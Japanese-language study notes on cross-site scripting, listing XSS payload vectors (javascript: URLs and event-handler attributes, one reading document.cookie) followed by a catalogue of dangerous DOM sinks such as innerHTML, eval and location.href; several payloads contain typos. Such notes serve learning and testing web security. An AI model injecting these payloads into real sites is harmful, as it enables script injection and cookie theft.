javascript:alert(1)が使える
<a href="javascript:alert(document.cookie)">Click" < /a>

<iframe src="javascript:alert(1)">
<form action="javascript:alert(1)">
<input / button formaction="javascript:alert(1)">
<base href="javascript:alert(1)">
<animation attributeName / values = "javascript:xxx">

<img oneerror="alert(1)">
<svg onload="alert(1)">
<body onload="alert(1)">
<input onfocus="alert(1)">
<details ontoggle="alert(1)">
<maraquee onstart="alert(1)">

onmouseover / onclick / onketdown="alert(1)"

### ③ レンダリング・実行される「危険な Sink」一覧

JavaScript側でデータ（Source）を受け取り、実行や描画を行ってしまう関数・属性です。

#### 1. HTMLコードとして解釈・挿入される Sink

文字列内に `<script>` や `<img onerror=...>` があると発動します。

- **DOM属性:** `innerHTML`, `outerHTML`
    
- **DOM API:** `document.write()`, `document.writeln()`
    
- **jQuery:** `$.html()`, `$.append()`, `$.prepend()`, `$.after()`, `$.before()`
    

#### 2. JavaScriptコードとして直接評価される Sink

文字列そのものがJavaScriptプログラムとして実行されます。

- **JavaScript標準関数:** `eval()`
    
- **タイマー系:** `setTimeout("コード", 1000)`, `setInterval("コード", 1000)`
    
- **関数生成:** `new Function("コード")`
    
- **Web Worker:** `new Worker("data:text/javascript,...")`
    

#### 3. 属性・ナビゲーションとして代入される Sink

`javascript:` スキームが渡されると実行されます。

- **URL遷移:** `location.href`, `location.assign()`, `location.replace()`, `window.open()`
    
- **属性書き換え:** `element.setAttribute("href", ...)`
    
- **jQuery属性:** `$.attr("href", ...)`, `$.attr("src", ...)`
